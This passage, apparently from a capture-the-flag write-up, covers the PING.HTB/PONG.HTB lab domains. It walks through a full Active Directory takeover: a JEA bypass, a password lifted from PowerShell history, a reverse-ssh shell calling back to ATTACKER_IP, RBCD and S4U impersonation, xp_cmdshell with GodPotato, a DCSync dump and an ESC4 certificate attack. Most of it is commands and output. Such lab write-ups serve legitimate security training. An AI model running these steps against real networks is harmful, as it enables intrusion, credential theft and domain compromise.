type, so only the handful of cmdlets the administrator explicitly allowed are reachable from inside the
runspace. However, the constraint is easy to sidestep. Wrapping a command in a script block causes it to be
evaluated in a way that escapes the language mode restriction, so anything placed inside &{ ... } runs
normally. Let's retry with whoami /all wrapped.


  $ KRB5CCNAME=./pong_gmsa_combined.ccache proxychains -q python3 jea.py '&{ whoami /all }'


  USER INFORMATION
  ----------------
  User Name             SID
  ================= ==============================================
  pong\pong_gmsa$       S-1-5-21-2410575906-3092493790-2123333151-1123
  <SNIP>


With the constraint bypassed, we can browse the disk freely. Let's start by listing the Documents folder of
the pong_gmsa$ profile.

  $ KRB5CCNAME=./pong_gmsa_combined.ccache proxychains -q python3 jea.py '&{ ls
  \users\pong_gmsa$\Documents }'


  Directory: C:\Users\pong_gmsa$\Documents


  Mode                      LastWriteTime              Length Name
  ----                      -------------              ------ ----
  -a----              1/16/2026   2:48 PM               1982 ITAccess.psrc
  -a----              1/16/2026   2:48 PM                987 JEAconfig_backup.pssc


Two JEA -related files sit here: a session configuration backup, JEAconfig_backup.pssc , and a role
capability file, ITAccess.psrc . A .pssc describes the session itself, such as what runs the endpoint, which
user maps to which role capability, and which language mode to enforce. A .psrc lists the actual cmdlets,
functions, and providers that a given role is allowed to touch. Reading the .pssc first tells us who this
endpoint was built for and which role capability it pulls in.


  $ KRB5CCNAME=./pong_gmsa_combined.ccache proxychains -q python3 jea.py '&{ cat
  \users\pong_gmsa$\Documents\JEAconfig_backup.pssc }'


  <SNIP>
  SchemaVersion = '2.0.0.0'
  Author = 'Administrator'
  SessionType = 'RestrictedRemoteServer'
  LanguageMode = 'ConstrainedLanguage'
  RunAsVirtualAccount = $true
  RoleDefinitions = @{ 'Pong\C.Carlssen' = @{ RoleCapabilities = 'ITAccess' } }
  <SNIP>


The RoleDefinitions block confirms the endpoint was built for Pong\C.Carlssen and binds that user to
the ITAccess role capability. That is the file we need to read next, since it lists the commands we have
inside the session.


  $ KRB5CCNAME=./pong_gmsa_combined.ccache proxychains -q python3 jea.py '&{ cat
  \users\pong_gmsa$\Documents\ITAccess.psrc }'


  <SNIP>
  VisibleCmdlets = @(
         'Get-ADUser',
         'Get-ADGroup',
         'Get-ADGroupMember',
         'Get-History',
         'Get-Content'
  )
  VisibleFunctions = @('TabExpansion2')
  <SNIP>

Get-History on the whitelist is the hint. PowerShell persists per-user command history to a PSReadLine
file on disk, and if the operator who built this endpoint ever typed anything sensitive in their own pwsh
session, it will have been written there verbatim. Let's dump the history file for the pong_gmsa$ profile.


  $ KRB5CCNAME=./pong_gmsa_combined.ccache proxychains -q python3 jea.py '&{ Get-Content
  \users\pong_gmsa$\appdata\roaming\microsoft\windows\powershell\psreadline\ConsoleHost_hist
  ory.txt | Out-String }'


  <SNIP>
  Get-ADGroup -Filter * -Server pong.htb
  Get-ADGroup "remote management users" -server pong.htb
  $c = New-Object System.Management.Automation.PSCredential("pong\c.carlssen",$(ConvertTo-
  SecureString -AsPlainText -Force "A()DUJ!@414"))
  Enter-PSSession -ComputerName dc2.pong.htb -Credential $c
  <SNIP>


Right in the middle of the history is a command that builds a PSCredential object for Pong\C.Carlssen
with the password embedded in clear text, so we now have the password A()DUJ!@414 .

With credentials for C.Carlssen in hand, let's try to get a shell on the second Domain Controller. Evil-
WinRM refuses to authenticate and fails with Server not found in Kerberos database , so we go a
different way.


  $ evil-winrm -i dc2.pong.htb -u C.Carlssen -p 'A()DUJ!@414' -r PONG.HTB


  Evil-WinRM shell v3.7
  Info: Establishing connection to remote endpoint
  Error: An error of type GSSAPI::GssApiError happened, message is gss_init_sec_context did
  not return GSS_S_COMPLETE: Unspecified GSS failure.            Minor code may provide more
  information
  Server not found in Kerberos database


  Error: Exiting with code 1


On DC1 we can use RunasCs.exe to spawn a process in C.Carlssen's context, passing -l 9 for a
network-only logon so that Kerberos handles authentication. The question is what will we launch under
that logon? A plain cmd.exe is useless because RunasCs runs non-interactively, since we would get no
stdin .

reverse-ssh solves the problem in one binary. It is a small Go project that runs an SSH server on the
attacker side and ships a client stub for Windows. The stub dials out to the server and, in -p mode, binds a
local port on the attacker that proxies straight into a real PowerShell session on the target. That gives us a
proper interactive shell with full stdin/stdout , authenticated with the tool's default password and
reachable with any standard ssh client. So we hand reverse-ssh.exe to RunasCs as the command to run,
pointed back at our host.

On the attacker side, we start the reverse-ssh server first. The -p 8000 is the port the Windows stub will
dial back into, and -b 9000 is the local port range used to allocate the per-connection proxy listener that
drops us into a PowerShell on the target.


  $ ./reverse-ssh -v -b 9000 -p 8000
  2026/08/17 20:33:55 Starting ssh server on :8000
  2026/08/17 20:33:55 Success: listening on [::]:8000


Back on DC1 , we push both binaries into a writable directory with Evil-WinRM's built-in upload , then
invoke RunasCs to launch reverse-ssh.exe under C.Carlssen's token.


  PS C:\Programdata> upload runascs.exe
  PS C:\Programdata> upload reverse-ssh.exe
  PS C:\Programdata> .\runascs.exe -l 9 c.carlssen 'A()DUJ!@414' -d pong.htb ".\reverse-
  ssh.exe -p 8000 ATTACKER_IP"


Back on the attacker side, reverse-ssh accepts the inbound connection, authenticates it with its baked-in
password, and binds a local SSH port on 127.0.0.1:8888 that proxies straight into a PowerShell session
running on DC1 as C.Carlssen .


  $ ./reverse-sshx64 -v -b 9000 -p 8000
  2026/02/04 Starting ssh server on :8000
  2026/02/04 Success: listening on [::]:8000
  2026/02/04 Successful authentication with password from reverse@192.168.22.222
  2026/02/04 Attempt to bind at 127.0.0.1:8888 granted
  2026/02/04 New connection from 192.168.22.222: PING\C.Roberts on dc1 reachable via
  127.0.0.1:8888


We SSH into that bound port with the tool's default password, letmeinbrudipls , and land in the
interactive PowerShell session. From there, a single Enter-PSSession hop takes us to DC2 , where we can
read the user flag.


  $ ssh localhost -p 8888
  root@localhost's password: letmeinbrudipls


  Windows PowerShell
  Copyright (C) Microsoft Corporation. All rights reserved.
  PS C:\Windows\system32> whoami
  ping\c.roberts


  PS C:\Windows\system32> Enter-PSSession -ComputerName dc2.pong.htb


  PS C:\Users\C.Carlssen\Documents> whoami; hostname
  pong\c.carlssen
  DC2


  PS C:\Users\C.Carlssen\Documents> type C:\Users\C.Carlssen\Desktop\user.txt

Privilege Escalation
Checking the group memberships of C.Carlssen on DC2 shows the account belongs to a group called IT
Service Admins .


  PS C:\Users\C.Carlssen\Documents> whoami /all


  USER INFORMATION
  ----------------
  User Name          SID
  =============== ==============================================
  pong\c.carlssen S-1-5-21-2410575906-3092493790-2123333151-1110


  GROUP INFORMATION
  -----------------
  Group Name                 Type     SID                                                  Attributes
  ======================= ====== ===============================================
  ==============================================
  <SNIP>
  pong\IT Service Admins     Group    S-1-5-21-2410575906-3092493790-2123333151-1108       Mandatory
  group, Enabled by default, Enabled group
  <SNIP>


A membership like that usually hints at some kind of delegated control. Before we can ask bloodyAD about
it from our machine, we need a .ccache for C.Carlssen to authenticate with, so let's mint one from the
password we recovered out of the PSReadLine history.


  $ proxychains getTGT.py pong.htb/c.carlssen:'A()DUJ!@414' -dc-ip dc2.pong.htb
  <SNIP>
  [*] Saving ticket in c.carlssen.ccache


With the ticket in place, let's ask bloodyAD what C.Carlssen can write to.


  $ KRB5CCNAME=./c.carlssen.ccache proxychains -q bloodyad -k -d pong.htb --host
  dc2.pong.htb get writable


  distinguishedName: CN=C.Carlssen,CN=Users,DC=pong,DC=htb
  permission: WRITE


  distinguishedName: CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb
  permission: WRITE


  distinguishedName: CN=svc_print,OU=Service Accounts,DC=pong,DC=htb
  permission: WRITE


  distinguishedName: CN=svc_ldap,OU=Service Accounts,DC=pong,DC=htb
  permission: WRITE

  <SNIP>


The account has WRITE over three service accounts: svc_sql , svc_print , and svc_ldap . A targeted
Kerberoast against them does not get us anywhere, since none of the passwords are weak, but svc_sql is
interesting for another reason. Its SPN is registered for MSSQLSVC/dc2.pong.htb .


  $ KRB5CCNAME=./c.carlssen.ccache proxychains -q GetUserSPNs.py -k -no-pass -dc-host
  dc2.pong.htb pong.htb/c.carlssen


  ServicePrincipalName       Name      MemberOf    PasswordLastSet                  LastLogon
            Delegation
  ---------------------      -------   --------    --------------------------       --------------------
  ------    ----------
  mssqlsvc/dc2.pong.htb      svc_sql               2026-01-16 19:55:30.915079       2026-11-17
  17:54:20.261853


A quick netstat from the Enter-PSSession shell on DC2 confirms the service is actually listening on
1433 .


  PS C:\Users\C.Carlssen\Documents> netstat -antp tcp


  Active Connections
    Proto    Local Address             Foreign Address           State              Offload State
    TCP      0.0.0.0:88                0.0.0.0:0                 LISTENING          InHost
    TCP      0.0.0.0:135               0.0.0.0:0                 LISTENING          InHost
    TCP      0.0.0.0:389               0.0.0.0:0                 LISTENING          InHost
    TCP      0.0.0.0:445               0.0.0.0:0                 LISTENING          InHost
    TCP      0.0.0.0:464               0.0.0.0:0                 LISTENING          InHost
    TCP      0.0.0.0:593               0.0.0.0:0                 LISTENING          InHost
    TCP      0.0.0.0:636               0.0.0.0:0                 LISTENING          InHost
    TCP      0.0.0.0:1433              0.0.0.0:0                 LISTENING          InHost
  <SNIP>


Since the SQL Server runs as svc_sql and we have GenericWrite over it, we can configure Resource
Based Constrained Delegation on the account. The usual SPN-less RBCD trick relies on RC4 , which this
environment rejects, but a gMSA is treated as a domain computer even without its own SPN , so
pong_gmsa$ meets the requirements. Let's point the delegation at it.


  $ KRB5CCNAME=./c.carlssen.ccache proxychains -q bloodyad -k -d pong.htb --host
  dc2.pong.htb add rbcd svc_sql pong_gmsa$


  [!] No security descriptor has been returned, a new one will be created
  [+] pong_gmsa$ can now impersonate users on svc_sql via S4U2Proxy


With the delegation set, we use the pong_gmsa$ TGT to run an S4U request and impersonate a member of
the Database Admins group, which gets us a ticket with database owner rights on the SQL Server .

  $ KRB5CCNAME=./c.carlssen.ccache proxychains -q getST.py -k -no-pass -spn
  ldap/dc2.pong.htb -dc-ip dc2.pong.htb pong.htb/c.carlssen


  [*] Getting ST for user
  [*] Saving ticket in c.carlssen@ldap_dc2.pong.htb@PONG.HTB.ccache


One thing to watch out for is that trying to impersonate the built-in Administrator fails with
KDC_ERR_BADOPTION , because the account is marked sensitive and cannot be delegated. However, any
ordinary member of Database Admins works, so let's look up the group and pick one. bloodyAD returns
C.Adam and P.Reiner .


  $ KRB5CCNAME=./c.carlssen@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  pong.htb -k --host dc2.pong.htb get object "Database Admins" --attr member


  distinguishedName: CN=Database Admins,CN=Users,DC=pong,DC=htb
  member: CN=C.Adam,CN=Users,DC=pong,DC=htb; CN=P.Reiner,CN=Users,DC=pong,DC=htb


Running S4U impersonating c.adam gets us the service ticket.


  $ KRB5CCNAME=./pong_gmsa$.ccache proxychains -q getST.py -k -no-pass pong.htb/pong_gmsa$ -
  impersonate c.adam -spn mssqlsvc/dc2.pong.htb


  [*] Impersonating c.adam
  [*] Requesting S4U2self
  [*] Requesting S4U2Proxy
  [*] Saving ticket in c.adam@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache


Presenting that ticket to mssqlclient.py drops us into the database as the database owner, dbo .


  $ KRB5CCNAME=./c.adam@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache proxychains -q mssqlclient.py
  -k -no-pass dc2.pong.htb -windows-auth


  <SNIP>
  SQL (pong\C.Adam     dbo@master)>


As database owner, we can enable xp_cmdshell and run commands under the SQL Server service
account. Checking the token of that account shows it holds SeImpersonatePrivilege .

  SQL (pong\C.Adam     dbo@master)> enable_xp_cmdshell
  SQL (pong\C.Adam     dbo@master)> xp_cmdshell whoami /all
  <SNIP>
  pong\svc_sql S-1-5-21-2410575906-3092493790-2123333151-1119
  <SNIP>
  Privilege Name                     Description                                     State
  ============================= ========================================= ========
  <SNIP>
  SeImpersonatePrivilege             Impersonate a client after authentication Enabled
  <SNIP>


SeImpersonatePrivilege is the usual ingredient for a potato-style local privilege escalation. Since DC2
cannot reach back to us for a download, we upload the GodPotato exploit using mssqlclient's built-in
upload command.


  SQL (pong\C.Adam     dbo@master)> upload GodPotato.exe \users\svc_sql\Desktop\g.exe
  <SNIP>
  [+] Uploading...
  [+] Uploaded
  [+] MD5 hashes match


Running the potato swaps the token to nt authority\system .


  SQL (pong\C.Adam     dbo@master)> xp_cmdshell C:\users\svc_sql\Desktop\g.exe -cmd "cmd /c
  whoami"
  <SNIP>
  nt authority\system


Rather than messing around with a SYSTEM shell interactively, let's use the elevated execution to add
C.Carlssen to the local administrators group of the Domain Controller. The cleanest way to dodge cmd
quoting hell inside xp_cmdshell is to stage a one-line .bat first.


  SQL> xp_cmdshell echo net localgroup administrators c.carlssen /add >
  C:\users\svc_sql\Desktop\p.bat
  SQL> xp_cmdshell C:\users\svc_sql\Desktop\g.exe -cmd "C:\users\svc_sql\Desktop\p.bat"


With local administrator rights on DC2 , we can use secretsdump.py to run a DCSync and dump all the
domain's secrets, including the machine account keys and the credentials of the domain's users. At this
point, PONG.HTB is fully compromised.

  $ KRB5CCNAME=./c.carlssen.ccache proxychains -q secretsdump.py -k -no-pass dc2.pong.htb


  [*] Target system bootKey: 0xdee71f7ea0e118519be7765b9db41a65
  [*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
  Administrator:500:aad3b435b51404eeaad3b435b51404ee:a24454d98e39a4a6d022b5d3e64c9e71:::
  [*] Dumping LSA Secrets
  [*] $MACHINE.ACC
  pong\DC2$:aes256-cts-hmac-sha1-
  96:107e0f1936e3db795c13c9196c8e7d2ba09b39ac424c159fe38c883538168bb9
  pong\DC2$:aes128-cts-hmac-sha1-96:4d4c2a11b9693c7fd0a4d4354b85ff74
  <SNIP>


ESC4
Owning the second forest is not the end of the road, because the root flag lives on DC1 in PING.HTB . Going
back to the earlier Certipy output, one more misconfiguration is worth a second look; the group CA
Managers has Write privileges over the SmartcardAuthentication template, which is the ESC4 condition.
Write access on a template lets an attacker rewrite the template into something vulnerable. Checking the
members of CA Managers shows a principal referenced by a SID that does not resolve inside PING.HTB ,
which is the signature of a foreign principal.

Let's use our first shell from DC1 as c.roberts to check:


  *Evil-WinRM* PS C:\Users\C.Roberts\Documents> Get-ADGroup "CA Managers" -Properties member


  DistinguishedName : CN=CA Managers,CN=Users,DC=ping,DC=htb
  GroupCategory         : Security
  GroupScope            : DomainLocal
  member                : {CN=S-1-5-21-2410575906-3092493790-2123333151-
  1124,CN=ForeignSecurityPrincipals,DC=ping,DC=htb, CN=P.Paul,CN=Users,DC=ping,DC=htb,
  CN=M.Wallace,CN=Users,DC=ping,DC=htb}
  Name                  : CA Managers
  ObjectClass           : group
  ObjectGUID            : c449fcb9-129a-4872-b2e6-6881cd53d54f
  SamAccountName        : CA Managers
  SID                   : S-1-5-21-750635624-2058721901-1932338391-2627


Resolving that SID in the other forest gives us R.Martinelli from PONG.HTB .


  $ KRB5CCNAME=./c.carlssen@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  pong.htb -k --host dc2.pong.htb get object S-1-5-21-2410575906-3092493790-2123333151-1124
  --attr sAMAccountName


  distinguishedName: CN=R.Martinelli,CN=Users,DC=pong,DC=htb
  sAMAccountName: R.Martinelli

This is convenient, because we already compromised PONG.HTB through the DCSync above and have the
AES256 key of R.Martinelli . We can request a TGT for the account using that key, then run through the
same cross-forest ticket dance, asking for a referral TGT for krbtgt/ping.htb and finally, a service ticket
for the HOST service on DC1 , which is the SPN that Certipy expects.


  $ proxychains -q getTGT.py pong.htb/r.martinelli -aesKey
  61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98


  [*] Saving ticket in r.martinelli.ccache


  $ KRB5CCNAME=./r.martinelli.ccache proxychains -q getST.py -k -no-pass
  pong.htb/r.martinelli -spn krbtgt/ping.htb


  [*] Getting ST for user
  [*] Saving ticket in r.martinelli@krbtgt_PING.HTB@PONG.HTB.ccache


  $ KRB5CCNAME=./r.martinelli@krbtgt_PING.HTB@PONG.HTB.ccache proxychains -q getST.py -k -
  no-pass ping.htb/r.martinelli -spn HOST/dc1.ping.htb


  [*] Getting ST for user
  [*] Saving ticket in r.martinelli@HOST_dc1.ping.htb@PING.HTB.ccache


  $ KRB5CCNAME=./r.martinelli@krbtgt_PING.HTB@PONG.HTB.ccache proxychains -q getST.py -k -
  no-pass ping.htb/r.martinelli -spn LDAP/dc1.ping.htb


  [*] Getting ST for user
  [*] Saving ticket in r.martinelli@LDAP_dc1.ping.htb@PING.HTB.ccache


certipy template needs both tickets in the same cache, the HOST one for the RPC bind, and the LDAP
one for the directory bind that reads and rewrites the template. We fold them into a single .ccache so
Kerberos picks the right one automatically.


  $ python3 -c "
  from impacket.krb5.ccache import CCache
  c = CCache.loadFile('r.martinelli@HOST_dc1.ping.htb@PING.HTB.ccache')
  l = CCache.loadFile('r.martinelli@LDAP_dc1.ping.htb@PING.HTB.ccache')
  c.credentials.extend(l.credentials)
  c.saveFile('r.martinelli_combined.ccache')
  "


Certipy still has issues with cross-domain setups like this, and even in Certipy 5.1.0 , the template edit
fails with LdapErr data 52e on the LDAP bind, and the follow-up RPC bind returns. The cause is that
certipy.lib.kerberos.get_tgs returns the client's realm ( PONG.HTB ) as domain , and Impacket then
builds the GSSAPI authenticator against that realm even though the service ticket is in PING.HTB . Referring
to this issue from the Certipy project, it seems that it's a known problem. With some research, we find this
PR that should fix our issue.

Fetch and integrate the PR.


  # certipy/lib/kerberos.py, in get_tgs, just before `return kdc_rep, ..., username,
  domain`:
  try:
         srv_realm = str(ticket["ticket"]["realm"])
         if srv_realm and srv_realm != domain:
                domain = srv_realm
  except Exception:
         pass


With the patch in place and the combined .ccache ready, certipy template can overwrite
SmartcardAuthentication with the default permissive configuration: an empty nTSecurityDescriptor
ACE list that grants Read/Enroll to Authenticated Users, msPKI-Enrollment-Flag = 0 (no manager
approval), msPKI-Certificate-Name-Flag = 1 (enrollee supplies subject), and a Client Authentication EKU .
This turns the template into a textbook ESC1 primitive.


  $ KRB5CCNAME=./r.martinelli_combined.ccache certipy template -k -no-pass -target
  dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.99.213 -template
  "SmartcardAuthentication" -write-default-configuration


  <SNIP>
  [*] Successfully updated 'SmartcardAuthentication'


Now that the template lets us pick our own identity, let's request a certificate for the built-in administrator
of PING.HTB , supplying the UPN and the SID so the certificate maps cleanly to that account.


  $ KRB5CCNAME=./r.martinelli@HOST_dc1.ping.htb@PING.HTB.ccache certipy req -k -no-pass -
  target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.99.213 -template
  "SmartcardAuthentication" -ca ping-dc1-ca -upn administrator@ping.htb -sid S-1-5-21-
  750635624-2058721901-1932338391-500


  [*] Requesting certificate via RPC
  [*] Request ID is 20
  [*] Successfully requested certificate
  [*] Got certificate with UPN 'administrator@ping.htb'
  [*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-500'
  [*] Wrote certificate and private key to 'administrator.pfx'


Authenticating with that certificate gives us a TGT for the PING.HTB Administrator .

  $ certipy auth -pfx administrator.pfx -domain ping.htb -username administrator -dc-ip
  10.129.99.213


  Certipy v5.1.0 - by Oliver Lyak (ly4k)
  [*] Certificate identities:
  [*]      SAN UPN: 'administrator@ping.htb'
  [*]      Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
  [*] Using principal: 'administrator@ping.htb'
  [*] Trying to get TGT...
  [*] Got TGT
  [*] Saving credential cache to 'administrator.ccache'
  [*] Got hash for 'administrator@ping.htb':
  aad3b435b51404eeaad3b435b51404ee:63905deb12b527aadfdbc26d3f423eff


Finally, we can load the Administrator's .ccache and connect to dc1.ping.htb via evil-winrm .


  $ KRB5CCNAME=./administrator.ccache evil-winrm -i dc1.ping.htb -r PING.HTB


  Evil-WinRM shell v3.9
  <SNIP>
  *Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
  ping\administrator


The root flag can be obtained at C:\Users\Administrator\Desktop\root.txt .


  *Evil-WinRM* PS C:\Users\Administrator\Documents> type
  C:\Users\Administrator\Desktop\root.txt
